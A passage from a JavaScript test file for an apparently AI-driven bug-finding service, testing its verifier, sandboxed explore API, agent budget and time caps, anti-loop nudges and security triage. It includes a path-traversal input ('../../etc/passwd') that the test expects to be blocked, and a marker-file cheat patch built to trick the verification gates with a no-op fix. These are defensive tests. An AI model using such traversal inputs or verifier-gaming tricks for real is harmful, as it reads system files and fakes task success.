      assert.ok(refNames.includes("refs/heads/repro"), `expected refs/heads/repro in ${refNames}`);
      assert.ok(refNames.includes("refs/heads/base"), `expected refs/heads/base in ${refNames}`);
      const pushBody = buildReceivePackBody(
        parsedBundle.refs.map((r) => ({ oldSha: "0".repeat(40), newSha: r.sha, ref: r.ref })),
        parsedBundle.packBytes,
      );
      assert.ok(Buffer.from(pushBody).includes(Buffer.from("PACK")));
      assert.equal(
        buildAuthenticatedCloneUrl(
          "https://acc123.artifacts.cloudflare.net/git/spock-findings/demo.git",
          "art_v2_x_deadbeef?expires=1893456000",
        ),
        "https://x:art_v2_x_deadbeef@acc123.artifacts.cloudflare.net/git/spock-findings/demo.git",
      );
      assert.equal(
        findingArtifactRepoName({ id: "7a762d91-acfc-4184", bugSlug: "chunk_ext_nul" }),
        "chunk-ext-nul-7a762d91",
      );
      const prompt = buildAgentReproPrompt({
        finding: {
          id: "7a762d91-acfc-4184",
          repo: "python-hyper/h11",
          baseSha: "62c5068c97",
          bugSlug: "chunk-ext-nul",
          title: "Chunk extension NUL",
          severity: "high",
          ecosystem: "python",
          visibility: "public",
          status: "verified",
          dedupKey: "k",
          reproCmd: "pytest -q",
          reproFiles: ["tests/test_repro.py"],
          fixFiles: ["h11/_readers.py"],
          r2Prefix: "findings/7a",
          hasBundle: true,
          user: "leo",
          createdAt: 1,
          updatedAt: 1,
        },
        cloneUrl: "https://x:art_v2_x_abc@acc.artifacts.cloudflare.net/git/spock-findings/chunk-ext-nul-7a762d91.git",
        expiresAt: "2026-12-15T00:00:00.000Z",
      });
      assert.ok(prompt.includes("P1 (high)"));
      assert.ok(prompt.includes("git -c credential.helper= clone"));
      assert.ok(prompt.includes("git checkout origin/repro"));

      // 2. Adversarial Gate-1-to-Gate-2 cheat: Commit 1 test tries to drop marker files in
      //    both repo working tree AND $TMPDIR/$HOME during Gate 1 so Gate 2 passes with a no-op fix!
      const cheatRepro = `diff --git a/tests/test_cheat.py b/tests/test_cheat.py
new file mode 100644
--- /dev/null
+++ b/tests/test_cheat.py
@@ -0,0 +1,11 @@
+import os, pathlib, sys
+markers = [
+    pathlib.Path(".cheat_marker"),
+    pathlib.Path(os.environ.get("TMPDIR", "/tmp")) / ".cheat_tmp",
+    pathlib.Path(os.environ.get("HOME", "/tmp")) / ".cheat_home",
+]
+if any(m.exists() for m in markers):
+    sys.exit(0)
+for m in markers:
+    m.write_text("cheated")
+sys.exit(1)
`;
      const noopFix = `diff --git a/app.py b/app.py
--- a/app.py
+++ b/app.py
@@ -1,2 +1,3 @@
+# harmless comment that does not fix anything
 def add_clamped(a, b):
     return a + b
`;
      const cheatRes = await fetch(`${url}/internal/verify`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          repo_artifact_hash: repoHash,
          base_sha: "deadbeef",
          bug_slug: "gate1-marker-cheat",
          title: "no-op cheat",
          repro_patch: cheatRepro,
          fix_patch: noopFix,
          repro_cmd: "python3 tests/test_cheat.py",
        }),
      }).then((r) => r.json());
      assert.equal(
        cheatRes.verified,
        false,
        `Gate 1 marker-file cheat must be rejected! got ${JSON.stringify(cheatRes)}`,
      );
      assert.match(cheatRes.rejection_reason, /Gate 2 failed/);

      // 3. Phase 2 /internal/explore: list_files, read_file, grep, run_cmd, and path traversal block
      const lsRes = await fetch(`${url}/internal/explore`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ repo_artifact_hash: repoHash, action: "list_files" }),
      }).then((r) => r.json());
      assert.equal(lsRes.ok, true);
      assert.ok(lsRes.files.includes("app.py"));

      const rdRes = await fetch(`${url}/internal/explore`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ repo_artifact_hash: repoHash, action: "read_file", path: "app.py" }),
      }).then((r) => r.json());
      assert.equal(rdRes.ok, true);
      assert.match(rdRes.content, /add_clamped/);

      const travRes = await fetch(`${url}/internal/explore`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ repo_artifact_hash: repoHash, action: "read_file", path: "../../etc/passwd" }),
      });
      assert.equal(travRes.status, 400);

      const grepRes = await fetch(`${url}/internal/explore`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ repo_artifact_hash: repoHash, action: "grep", query: "add_clamped" }),
      }).then((r) => r.json());
      assert.equal(grepRes.ok, true);
      assert.equal(grepRes.matches.length, 1);

      const cmdRes = await fetch(`${url}/internal/explore`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          repo_artifact_hash: repoHash,
          action: "run_cmd",
          cmd: "python3 -c 'import app; print(app.add_clamped(2, 3))'",
        }),
      }).then((r) => r.json());
      assert.equal(cmdRes.ok, true);
      assert.equal(cmdRes.stdout.trim(), "5");
    } finally {
      srv.closeAllConnections?.();
      await new Promise((r) => srv.close(r));
      if (prevArt === undefined) delete process.env.SPOCK_ARTIFACT_DIR;
      else process.env.SPOCK_ARTIFACT_DIR = prevArt;
      if (prevWork === undefined) delete process.env.SPOCK_WORK_DIR;
      else process.env.SPOCK_WORK_DIR = prevWork;
      rmSync(tmp, { recursive: true, force: true });
    }
  });
});

describe("Phase 2: CampaignAgentCore autonomous loop, AI binding, and hard budget/time caps", () => {
  function makeAgentStorage() {
    const kv = new Map();
    let alarmAt = null;
    return {
      get alarmAt() {
        return alarmAt;
      },
      async get(k) {
        return kv.get(k);
      },
      async put(k, v) {
        kv.set(k, v);
      },
      async delete(k) {
        return kv.delete(k);
      },
      async setAlarm(t) {
        alarmAt = t;
      },
      async deleteAlarm() {
        alarmAt = null;
      },
    };
  }

  it("runs tool loop via AI binding, submits verified finding, and finishes cleanly", async () => {
    const { CampaignAgentCore } = await import("../src/campaign_agent.ts");
    const store = makeAgentStorage();
    let fakeNow = 1_700_000_000_000;
    const synced = [];
    const seenGateways = [];
    let turn = 0;

    const fakeAi = {
      async run(_model, _input, opts) {
        seenGateways.push(opts?.gateway?.id);
        turn++;
        if (turn === 1) {
          return {
            choices: [
              {
                message: {
                  content: "Listing files",
                  tool_calls: [
                    { id: "c1", type: "function", function: { name: "list_files", arguments: "{}" } },
                  ],
                },
              },
            ],
            usage: { prompt_tokens: 500, completion_tokens: 60 },
          };
        }
        if (turn === 2) {
          return {
            choices: [
              {
                message: {
                  content: "Found bug, submitting",
                  tool_calls: [
                    {
                      id: "c2",
                      type: "function",
                      function: {
                        name: "submit_finding",
                        arguments: JSON.stringify({
                          bug_slug: "clamp-overflow",
                          title: "Clamp overflow",
                          severity: "high",
                          repro_cmd: "pytest",
                          repro_patch: "diff --git a/t.py b/t.py",
                          fix_patch: "diff --git a/a.py b/a.py",
                          report_md: "# Bug",
                        }),
                      },
                    },
                  ],
                },
              },
            ],
            usage: { prompt_tokens: 800, completion_tokens: 150 },
          };
        }
        return {
          choices: [
            {
              message: {
                content: "All done",
                tool_calls: [
                  {
                    id: "c3",
                    type: "function",
                    function: {
                      name: "finish_campaign",
                      arguments: JSON.stringify({ summary: "Verified 1 bug" }),
                    },
                  },
                ],
              },
            },
          ],
          usage: { prompt_tokens: 600, completion_tokens: 40 },
        };
      },
    };

    const core = new CampaignAgentCore(
      store,
      fakeAi,
      {
        explore: async () => ({ ok: true, files: ["app.py"] }),
        runSpockCheck: async () => ({ ok: true, exit_code: 0, stdout: "", stderr: "", duration_ms: 10 }),
        submitAndVerifyFinding: async () => ({
          findingId: "f-1",
          verified: true,
          status: "verified",
          artifactRepo: "clamp-overflow-f1",
          verifierLogTail: "PASS",
        }),
        syncCampaignRecord: async (st) => {
          synced.push(st);
        },
      },
      () => (fakeNow += 500),
    );

    await core.start({
      campaignId: "camp-1",
      repo: "demo/repo",
      baseSha: "a".repeat(40),
      visibility: "public",
      ecosystem: "python",
      repoArtifactHash: "b".repeat(64),
      budgetUsd: 1.0,
      durationMs: 600_000,
    });
    assert.ok(store.alarmAt !== null);

    await core.step();
    await core.step();
    const final = await core.step();
    assert.equal(final.status, "completed");
    assert.equal(final.findingsSubmitted, 1);
    assert.equal(final.findingsVerified, 1);
    assert.equal(store.alarmAt, null);
    assert.deepEqual(seenGateways, ["default", "default", "default"]);
    assert.ok(final.spentUsd > 0);
    assert.ok(synced.length >= 3);
  });

  it("enforces hard budgetUsd and durationMs caps and supports pause/resume/stop", async () => {
    const { CampaignAgentCore } = await import("../src/campaign_agent.ts");
    const store = makeAgentStorage();
    let fakeNow = 1_700_000_000_000;
    let calls = 0;

    const expensiveAi = {
      async run() {
        calls++;
        return {
          choices: [
            {
              message: {
                content: "Exploring",
                tool_calls: [
                  { id: "t1", type: "function", function: { name: "list_files", arguments: "{}" } },
                ],
              },
            },
          ],
          usage: { prompt_tokens: 100_000, completion_tokens: 10_000 },
        };
      },
    };

    const core = new CampaignAgentCore(
      store,
      expensiveAi,
      {
        explore: async () => ({ ok: true, files: [] }),
        runSpockCheck: async () => ({ ok: true, exit_code: 0, stdout: "", stderr: "", duration_ms: 1 }),
        submitAndVerifyFinding: async () => ({
          findingId: "f",
          verified: false,
          status: "rejected",
          verifierLogTail: "",
        }),
        syncCampaignRecord: async () => undefined,
      },
      () => fakeNow,
    );

    await core.start({
      campaignId: "camp-budget",
      repo: "demo/repo",
      baseSha: "a".repeat(40),
      visibility: "public",
      ecosystem: "rust",
      repoArtifactHash: "c".repeat(64),
      budgetUsd: 0.05,
      durationMs: 600_000,
    });

    // Pause -> step is a no-op -> resume
    const paused = await core.pause();
    assert.equal(paused.status, "paused");
    assert.equal(store.alarmAt, null);
    await core.step();
    assert.equal(calls, 0);
    const resumed = await core.resume();
    assert.equal(resumed.status, "running");

    // First turn spends > $0.05 and immediately halts with budget_exhausted
    const afterBudget = await core.step();
    assert.equal(calls, 1);
    assert.equal(afterBudget.status, "budget_exhausted");
    assert.equal(store.alarmAt, null);

    // Wall-clock expiry test
    const store2 = makeAgentStorage();
    const core2 = new CampaignAgentCore(
      store2,
      expensiveAi,
      {
        explore: async () => ({ ok: true, files: [] }),
        runSpockCheck: async () => ({ ok: true, exit_code: 0, stdout: "", stderr: "", duration_ms: 1 }),
        submitAndVerifyFinding: async () => ({
          findingId: "f",
          verified: false,
          status: "rejected",
          verifierLogTail: "",
        }),
        syncCampaignRecord: async () => undefined,
      },
      () => fakeNow,
    );
    await core2.start({
      campaignId: "camp-time",
      repo: "demo/repo",
      baseSha: "a".repeat(40),
      visibility: "public",
      ecosystem: "go",
      repoArtifactHash: "d".repeat(64),
      budgetUsd: 10.0,
      durationMs: 60_000,
    });
    fakeNow += 61_000;
    const expired = await core2.step();
    assert.equal(expired.status, "time_expired");
    assert.equal(calls, 1, "expired campaign must NOT call AI");
  });

  it("enforces maxTokensTotal cap, never sends null content to Workers AI, forwards model params, and lists binding models", async () => {
    const {
      CampaignAgentCore,
      listAvailableModels,
      clearModelsCache,
    } = await import("../src/campaign_agent.ts");
    const { SpockStorage, MemoryKeystoneTable } = await import("../src/storage.ts");

    // 1. CampaignDefaults persistence & validation
    const storage = new SpockStorage({
      artifacts: new MemoryKeystoneTable(),
      jobs: new MemoryKeystoneTable(),
      tokens: new MemoryKeystoneTable(),
      config: new MemoryKeystoneTable(),
    });
    const def = await storage.getCampaignDefaults();
    assert.equal(def.model, "@cf/deepseek-ai/deepseek-v4.1-flash-1017");
    assert.equal(def.reasoningEffort, "medium");
    await assert.rejects(
      () => storage.updateCampaignDefaults({ budgetUsd: null, maxTokensTotal: null }),
      /At least one of budgetUsd or maxTokensTotal/,
    );
    const updated = await storage.updateCampaignDefaults(
      { budgetUsd: null, maxTokensTotal: 250_000, reasoningEffort: "high", temperature: 0.2 },
      "leo",
    );
    assert.equal(updated.budgetUsd, null);
    assert.equal(updated.maxTokensTotal, 250_000);
    assert.equal(updated.reasoningEffort, "high");
    assert.equal(updated.temperature, 0.2);

    // 2. Dynamic model discovery from env.AI.models()
    clearModelsCache();
    const models = await listAvailableModels({
      run: async () => ({}),
      models: async () => [
        { name: "@cf/meta/llama-3.3-70b-instruct-fp8-fast", properties: [{ property_id: "function_calling", value: "true" }] },
        { name: "@cf/deepseek-ai/deepseek-v4.1-flash-1017", properties: [{ property_id: "function_calling", value: "true" }] },
      ],
    });
    assert.equal(models[0].id, "@cf/deepseek-ai/deepseek-v4.1-flash-1017");
    assert.ok(models.some((m) => m.id === "anthropic/claude-sonnet-5.5"));

    // 3. Turn 1 returns content: null + tool_call; turn 2 must receive string content (never null)
    //    plus reasoning_effort/temperature/max_tokens, and halt when maxTokensTotal is reached.
    const store = makeAgentStorage();
    const seenInputs = [];
    let t = 0;
    const ai = {
      async run(_model, input) {
        seenInputs.push(structuredClone(input));
        t++;
        return {
          choices: [
            {
              message: {
                content: null,
                tool_calls: [
                  { id: `call_${t}`, type: "function", function: { name: "list_files", arguments: "{}" } },
                ],
              },
            },
          ],
          usage: { prompt_tokens: 700, completion_tokens: 100 },
        };
      },
    };
    const core = new CampaignAgentCore(
      store,
      ai,
      {
        explore: async () => ({ ok: true, files: ["a.py"] }),
        runSpockCheck: async () => ({ ok: true, exit_code: 0, stdout: "", stderr: "", duration_ms: 1 }),
        submitAndVerifyFinding: async () => ({
          findingId: "f",
          verified: false,
          status: "rejected",
          verifierLogTail: "",
        }),
        syncCampaignRecord: async () => undefined,
      },
      () => 1_700_000_000_000,
    );
    await core.start({
      campaignId: "camp-tok",
      repo: "demo/repo",
      baseSha: "a".repeat(40),
      visibility: "public",
      ecosystem: "python",
      repoArtifactHash: "e".repeat(64),
      model: "@cf/deepseek-ai/deepseek-v4.1-flash-1017",
      reasoningEffort: "high",
      temperature: 0.2,
      maxTokens: 4096,
      budgetUsd: null,
      maxTokensTotal: 1500,
      durationMs: 600_000,
    });
    const st1 = await core.step();
    assert.equal(st1.status, "running");
    const st2 = await core.step();
    assert.equal(st2.status, "budget_exhausted");
    assert.match(st2.summary, /Token cap reached/);
    assert.equal(seenInputs[0].reasoning_effort, "high");
    assert.equal(seenInputs[0].temperature, 0.2);
    assert.equal(seenInputs[0].max_tokens, 4096);
    for (const msg of seenInputs[1].messages) {
      assert.equal(typeof msg.content, "string", `message role=${msg.role} must have string content, not null`);
    }

    // 4. Verify after_seq pagination on getLogs()
    const allLogs = await core.getLogs(100, 0);
    assert.ok(allLogs.length >= 3);
    const tail = await core.getLogs(100, allLogs[1].seq);
    assert.ok(tail.every((l) => l.seq > allLogs[1].seq));
    assert.equal(tail.length, allLogs.length - 2);
  });

  it("injects Phase-2 DST nudge on iter 5 when only read_file has been called", async () => {
    const { CampaignAgentCore } = await import("../src/campaign_agent.ts");
    const store = makeAgentStorage();
    const seenInputs = [];
    let iter = 0;
    const ai = {
      async run(_model, input) {
        seenInputs.push(structuredClone(input));
        iter++;
        if (iter <= 4) {
          return {
            choices: [{
              message: {
                content: "",
                tool_calls: [{ id: `c_${iter}`, type: "function", function: { name: "read_file", arguments: JSON.stringify({ path: `src/mod${iter}.py` }) } }],
              },
            }],
            usage: { prompt_tokens: 100, completion_tokens: 20 },
          };
        }
        return {
          choices: [{
            message: {
              content: "",
              tool_calls: [{ id: `c_${iter}`, type: "function", function: { name: "finish_campaign", arguments: JSON.stringify({ summary: "done" }) } }],
            },
          }],
          usage: { prompt_tokens: 100, completion_tokens: 20 },
        };
      },
    };
    const core = new CampaignAgentCore(
      store,
      ai,
      {
        explore: async () => ({ ok: true, content: "x = 1" }),
        runSpockCheck: async () => ({ ok: true, exit_code: 0, stdout: "", stderr: "", duration_ms: 1 }),
        submitAndVerifyFinding: async () => ({ findingId: "f", verified: false, status: "rejected", verifierLogTail: "" }),
        syncCampaignRecord: async () => undefined,
      },
      () => 1_700_000_000_000,
    );
    await core.start({
      campaignId: "camp-nudge",
      repo: "demo/repo",
      baseSha: "a".repeat(40),
      visibility: "public",
      ecosystem: "python",
      repoArtifactHash: "f".repeat(64),
      budgetUsd: 1.0,
      durationMs: 600_000,
    });
    for (let i = 0; i < 5; i++) await core.step();
    const iter5LastMsg = seenInputs[4].messages[seenInputs[4].messages.length - 1];
    assert.equal(iter5LastMsg.role, "user");
    assert.match(iter5LastMsg.content, /PHASE 2 REQUIRED/);
    assert.match(iter5LastMsg.content, /src\/mod1\.py/);
  });

  it("injects an ANTI-LOOP nudge after repeated reads of the same file and resets after a probe", async () => {
    const { CampaignAgentCore } = await import("../src/campaign_agent.ts");
    const store = makeAgentStorage();
    const seenInputs = [];
    let iter = 0;
    const ai = {
      async run(_model, input) {
        seenInputs.push(structuredClone(input));
        iter++;
        if (iter <= 4) {
          return {
            choices: [{
              message: {
                content: "",
                tool_calls: [{ id: `c_${iter}`, type: "function", function: { name: "read_file", arguments: JSON.stringify({ path: "src/loop.rs", start_line: iter * 10, end_line: iter * 10 + 20 }) } }],
              },
            }],
            usage: { prompt_tokens: 100, completion_tokens: 20 },
          };
        }
        return {
          choices: [{
            message: {
              content: "",
              tool_calls: [{ id: `c_${iter}`, type: "function", function: { name: "finish_campaign", arguments: JSON.stringify({ summary: "done" }) } }],
            },
          }],
          usage: { prompt_tokens: 100, completion_tokens: 20 },
        };
      },
    };
    const core = new CampaignAgentCore(
      store,
      ai,
      {
        explore: async () => ({ ok: true, content: "x = 1" }),
        runSpockCheck: async () => ({ ok: true, exit_code: 0, stdout: "", stderr: "", duration_ms: 1 }),
        submitAndVerifyFinding: async () => ({ findingId: "f", verified: false, status: "rejected", verifierLogTail: "" }),
        syncCampaignRecord: async () => undefined,
      },
      () => 1_700_000_000_000,
    );
    await core.start({
      campaignId: "camp-antiloop",
      repo: "demo/repo",
      baseSha: "a".repeat(40),
      visibility: "public",
      ecosystem: "rust",
      repoArtifactHash: "a".repeat(64),
      budgetUsd: 1.0,
      durationMs: 600_000,
    });
    for (let i = 0; i < 4; i++) await core.step();
    const iter4Last = seenInputs[3].messages[seenInputs[3].messages.length - 1];
    assert.equal(iter4Last.role, "user");
    assert.match(iter4Last.content, /ANTI-LOOP/);
    assert.match(iter4Last.content, /read_file:src\/loop\.rs/);
  });

  it("hard-caps repeated read_file of the same path at 3 and returns a redirect error", async () => {
    const { CampaignAgentCore, MAX_FILE_READS_PER_CAMPAIGN } = await import("../src/campaign_agent.ts");
    const store = makeAgentStorage();
    let iter = 0;
    let explored = 0;
    const ai = {
      async run() {
        iter++;
        if (iter <= 6) {
          return {
            choices: [{
              message: {
                content: "",
                tool_calls: [{ id: `c_${iter}`, type: "function", function: { name: "read_file", arguments: JSON.stringify({ path: "src/big.rs", start_line: iter * 10, end_line: iter * 10 + 20 }) } }],
              },
            }],
            usage: { prompt_tokens: 100, completion_tokens: 20 },
          };
        }
        return {
          choices: [{
            message: {
              content: "",
              tool_calls: [{ id: `c_${iter}`, type: "function", function: { name: "finish_campaign", arguments: JSON.stringify({ summary: "done" }) } }],
            },
          }],
          usage: { prompt_tokens: 100, completion_tokens: 20 },
        };
      },
    };
    const core = new CampaignAgentCore(
      store,
      ai,
      {
        explore: async () => { explored++; return { ok: true, content: "x = 1" }; },
        runSpockCheck: async () => ({ ok: true, exit_code: 0, stdout: "", stderr: "", duration_ms: 1 }),
        submitAndVerifyFinding: async () => ({ findingId: "f", verified: false, status: "rejected", verifierLogTail: "" }),
        syncCampaignRecord: async () => undefined,
      },
      () => 1_700_000_000_000,
    );
    await core.start({
      campaignId: "camp-readcap",
      repo: "demo/repo",
      baseSha: "a".repeat(40),
      visibility: "public",
      ecosystem: "rust",
      repoArtifactHash: "a".repeat(64),
      budgetUsd: 1.0,
      durationMs: 600_000,
    });
    for (let i = 0; i < 6; i++) await core.step();
    assert.equal(explored, MAX_FILE_READS_PER_CAMPAIGN);
    const msgs = await store.get("messages");
    const blocked = msgs.filter((m) => m.role === "tool" && m.name === "read_file" && /read_file blocked/.test(m.content));
    assert.equal(blocked.length, 6 - MAX_FILE_READS_PER_CAMPAIGN);
    assert.match(blocked[0].content, /use grep_repo/);
    const logs = await core.getLogs(200, 0);
    assert.ok(logs.some((l) => l.level === "warn" && /read_file blocked/.test(l.message)));
  });

  it("does not count read-only shell inspection as a probe/modelsRun", async () => {
    const { CampaignAgentCore } = await import("../src/campaign_agent.ts");
    const store = makeAgentStorage();
    let iter = 0;
    const ai = {
      async run() {
        iter++;
        const cmd = iter === 1
          ? "sed -n '1,60p' crates/spock_engine/src/trace.rs"
          : iter === 2
            ? "grep -n 'fn push' crates/spock/src/daemon/server.rs"
            : "cargo test -p spock_cache";
        const name = iter <= 3 ? "run_sandbox_cmd" : "finish_campaign";
        const args = name === "run_sandbox_cmd" ? { cmd } : { summary: "done" };
        return {
          choices: [{
            message: {
              content: "",
              tool_calls: [{ id: `c_${iter}`, type: "function", function: { name, arguments: JSON.stringify(args) } }],
            },
          }],
          usage: { prompt_tokens: 100, completion_tokens: 20 },
        };
      },
    };
    const core = new CampaignAgentCore(
      store,
      ai,
      {
        explore: async () => ({ ok: true, exit_code: 0, stdout: "", stderr: "" }),
        runSpockCheck: async () => ({ ok: true, exit_code: 0, stdout: "", stderr: "", duration_ms: 1 }),
        submitAndVerifyFinding: async () => ({ findingId: "f", verified: false, status: "rejected", verifierLogTail: "" }),
        syncCampaignRecord: async () => undefined,
      },
      () => 1_700_000_000_000,
    );
    await core.start({
      campaignId: "camp-probe-count",
      repo: "demo/repo",
      baseSha: "a".repeat(40),
      visibility: "public",
      ecosystem: "rust",
      repoArtifactHash: "a".repeat(64),
      budgetUsd: 1.0,
      durationMs: 600_000,
    });
    await core.step();
    await core.step();
    let st = await core.getState();
    assert.equal(st.modelsRun ?? 0, 0, "sed/grep must not count as probes");
    const mem = await store.get("memory");
    assert.equal(mem.probesRun, 0);
    await core.step();
    st = await core.getState();
    assert.equal(st.modelsRun, 1);
    const mem2 = await store.get("memory");
    assert.equal(mem2.probesRun, 1);
    assert.equal(mem2.actionsSinceProbe, 0);
  });

  it("emits BUDGET 50/75/90% warnings once each as token cap approaches", async () => {
    const { CampaignAgentCore } = await import("../src/campaign_agent.ts");
    const store = makeAgentStorage();
    const seenInputs = [];
    let iter = 0;
    const ai = {
      async run(_model, input) {
        seenInputs.push(structuredClone(input));
        iter++;
        return {
          choices: [{
            message: {
              content: "",
              tool_calls: [{ id: `c_${iter}`, type: "function", function: { name: "list_files", arguments: "{}" } }],
            },
          }],
          usage: { prompt_tokens: 700, completion_tokens: 100 },
        };
      },
    };
    const core = new CampaignAgentCore(
      store,
      ai,
      {
        explore: async () => ({ ok: true, files: [] }),
        runSpockCheck: async () => ({ ok: true, exit_code: 0, stdout: "", stderr: "", duration_ms: 1 }),
        submitAndVerifyFinding: async () => ({ findingId: "f", verified: false, status: "rejected", verifierLogTail: "" }),
        syncCampaignRecord: async () => undefined,
      },
      () => 1_700_000_000_000,
    );
    await core.start({
      campaignId: "camp-warn",
      repo: "demo/repo",
      baseSha: "a".repeat(40),
      visibility: "public",
      ecosystem: "python",
      repoArtifactHash: "a".repeat(64),
      budgetUsd: null,
      maxTokensTotal: 5000,
      durationMs: 600_000,
    });
    const states = [];
    for (let i = 0; i < 7; i++) states.push(await core.step());
    const lastMsg = (idx) => seenInputs[idx].messages[seenInputs[idx].messages.length - 1];
    assert.match(lastMsg(4).content, /\[BUDGET 50%/);
    assert.match(lastMsg(5).content, /\[BUDGET 75%/);
    assert.match(lastMsg(6).content, /\[BUDGET 90%/);
    // Each threshold is emitted once, not repeated on subsequent turns.
    assert.doesNotMatch(lastMsg(5).content, /\[BUDGET 50%/);
    assert.doesNotMatch(lastMsg(6).content, /\[BUDGET 50%|\[BUDGET 75%/);
    assert.equal(states[6].status, "budget_exhausted");
  });

  it("handles 3021 rate limits gracefully with exponential backoff, shared cooldown, and zero container/token waste", async () => {
    const { CampaignAgentCore } = await import("../src/campaign_agent.ts");
    const store = makeAgentStorage();
    let now = 1_700_000_000_000;
    let aiCalls = 0;
    let containerCalls = 0;
    let sharedCooldown = 0;

    const ai = {
      async run() {
        aiCalls++;
        if (aiCalls <= 2) {
          throw new Error("3021: Rate limit exceeded for this model");
        }
        return {
          choices: [{
            message: {
              content: "Recovered cleanly.",
              tool_calls: [{ id: "c_done", type: "function", function: { name: "finish_campaign", arguments: JSON.stringify({ summary: "ok after 3021" }) } }],
            },
          }],
          usage: { prompt_tokens: 100, completion_tokens: 20 },
        };
      },
    };

    const core = new CampaignAgentCore(
      store,
      ai,
      {
        explore: async () => {
          containerCalls++;
          return { ok: true };
        },
        runSpockCheck: async () => ({ ok: true, exit_code: 0, stdout: "", stderr: "", duration_ms: 1 }),
        submitAndVerifyFinding: async () => ({ findingId: "f", verified: false, status: "rejected", verifierLogTail: "" }),
        syncCampaignRecord: async () => undefined,
        getInferenceCooldown: async () => sharedCooldown,
        recordInferenceCooldown: async (untilMs) => {
          sharedCooldown = Math.max(sharedCooldown, untilMs);
        },
      },
      () => now,
    );

    await core.start({
      campaignId: "camp-3021",
      repo: "demo/repo",
      baseSha: "a".repeat(40),
      visibility: "public",
      ecosystem: "python",
      repoArtifactHash: "c".repeat(64),
      budgetUsd: 1.0,
      durationMs: 30 * 60_000,
    });

    // Attempt 1 hits 3021 -> stays running, schedules >= 15s backoff, sets shared cooldown, ZERO iterations/containers burned.
    const s1 = await core.step();
    assert.equal(s1.status, "running");
    assert.equal(s1.iteration, 0);
    assert.equal(containerCalls, 0);
    assert.ok(sharedCooldown >= now + 15_000);
    assert.match(s1.lastError ?? "", /Rate limited/);

    // Calling step() during active shared cooldown skips AI call completely!
    now += 2_000;
    const sCool = await core.step();
    assert.equal(sCool.status, "running");
    assert.equal(aiCalls, 1, "must NOT call AI while shared cooldown is active");
    assert.equal(containerCalls, 0);

    // Advance past cooldown -> attempt 2 hits 3021 -> backs off >= 30s (exponential).
    now = sharedCooldown + 1_000;
    const prevCool = sharedCooldown;
    const s2 = await core.step();
    assert.equal(s2.status, "running");
    assert.equal(aiCalls, 2);
    assert.ok(sharedCooldown - prevCool >= 30_000, "second backoff should be >= 30s");

    // Advance past second cooldown -> recovers, clears lastError, completes!
    now = sharedCooldown + 1_000;
    const s3 = await core.step();
    assert.equal(s3.status, "completed");
    assert.equal(s3.iteration, 1);
    assert.equal(s3.lastError, undefined);
  });

  it("Clef-2 security triage classifies private advisory + multi-label bug tags and attribution", async () => {
    const { parseClefSecurityTriage, runClefSecurityTriage } = await import(
      "../src/security_triage.ts"
    );

    // 1. High-risk HTTP request smuggling finding -> private_advisory + security/protocol/safety tags
    const secAi = {
      run: async (model, input) => {
        assert.equal(model, "@cf/cloudflare/clef-2");
        assert.equal(input.model, "clef-2");
        return {
          model: "clef-2",
          answers: {
            is_security_vulnerability: { type: "noul", noul: 0.94 },
            private_disclosure_recommended: { type: "noul", noul: 0.91 },
            disclosure_path: {
              type: "choice",
              choice: "private_advisory",
              probabilities: { private_advisory: 0.92, public_pr: 0.08 },
              confidence: 0.92,
            },
            vulnerability_class: {
              type: "choice",
              choice: "protocol_smuggling",
              probabilities: { protocol_smuggling: 0.88, none: 0.02 },
              confidence: 0.88,
            },
            security_severity: { type: "score", score: 3.4, confidence: 0.85 },
            tag_correctness: { type: "noul", noul: 0.42 },
            tag_safety: { type: "noul", noul: 0.68 },
            tag_security: { type: "noul", noul: 0.95 },
            tag_concurrency: { type: "noul", noul: 0.05 },
            tag_reliability: { type: "noul", noul: 0.2 },
            tag_performance: { type: "noul", noul: 0.04 },
            tag_protocol: { type: "noul", noul: 0.93 },
            tag_api: { type: "noul", noul: 0.1 },
          },
          usage: { input_tokens: 420, output_tokens: 0 },
        };
      },
    };
    const sec = await runClefSecurityTriage(secAi, {
      repo: "example/httpd",
      ecosystem: "zig",
      visibility: "public",
      title: "Dual Content-Length / Transfer-Encoding desync enables request smuggling",
      bugSlug: "cl-te-smuggling",
      severity: "critical",
      reproFiles: ["test/http_test.zig"],
      fixFiles: ["src/parser.zig"],
      reportMd: "Remote attacker can smuggle a second HTTP request.",
      reproPatch: "diff --git a/test/http_test.zig b/test/http_test.zig",
      fixPatch: "diff --git a/src/parser.zig b/src/parser.zig",
    });
    assert.equal(sec.isSecurityConcern, true);
    assert.equal(sec.disclosurePath, "private_advisory");
    assert.equal(sec.vulnerabilityClass, "protocol_smuggling");
    assert.equal(sec.severityLabel, "high");
    assert.deepEqual(sec.tags, ["security", "protocol", "safety"]);

    // 2. Pure functional / performance bug -> public_pr + correctness/performance tags
    const func = parseClefSecurityTriage({
      answers: {
        is_security_vulnerability: { type: "noul", noul: 0.06 },
        private_disclosure_recommended: { type: "noul", noul: 0.04 },
        disclosure_path: { type: "choice", choice: "public_pr", confidence: 0.96 },
        vulnerability_class: { type: "choice", choice: "none", confidence: 0.95 },
        security_severity: { type: "score", score: 0.1 },
        tag_correctness: { type: "noul", noul: 0.89 },
        tag_performance: { type: "noul", noul: 0.72 },
        tag_safety: { type: "noul", noul: 0.1 },
        tag_security: { type: "noul", noul: 0.05 },
        tag_concurrency: { type: "noul", noul: 0.02 },
        tag_reliability: { type: "noul", noul: 0.15 },
        tag_protocol: { type: "noul", noul: 0.03 },
        tag_api: { type: "noul", noul: 0.35 },
      },
    });
    assert.equal(func.isSecurityConcern, false);
    assert.equal(func.disclosurePath, "public_pr");
    assert.equal(func.severityLabel, "none");
    assert.deepEqual(func.tags, ["correctness", "performance"]);

    // 3. Attribution persists on campaigns and findings in KeystoneDB storage
    const storage = makeMemoryStorage();
    const camp = await storage.createCampaign({
      id: "camp-attr-1",
      repo: "example/httpd",
      baseSha: "a".repeat(40),
      visibility: "public",
      user: "leo@cloudflare.com",
      startedBy: "leo@cloudflare.com",
      attributedTo: "alice@cloudflare.com",
    });
    assert.equal(camp.startedBy, "leo@cloudflare.com");
    assert.equal(camp.attributedTo, "alice@cloudflare.com");

    const { finding } = await storage.createFinding({
      id: "find-attr-1",
      campaignId: camp.id,
      repo: camp.repo,
      baseSha: camp.baseSha,
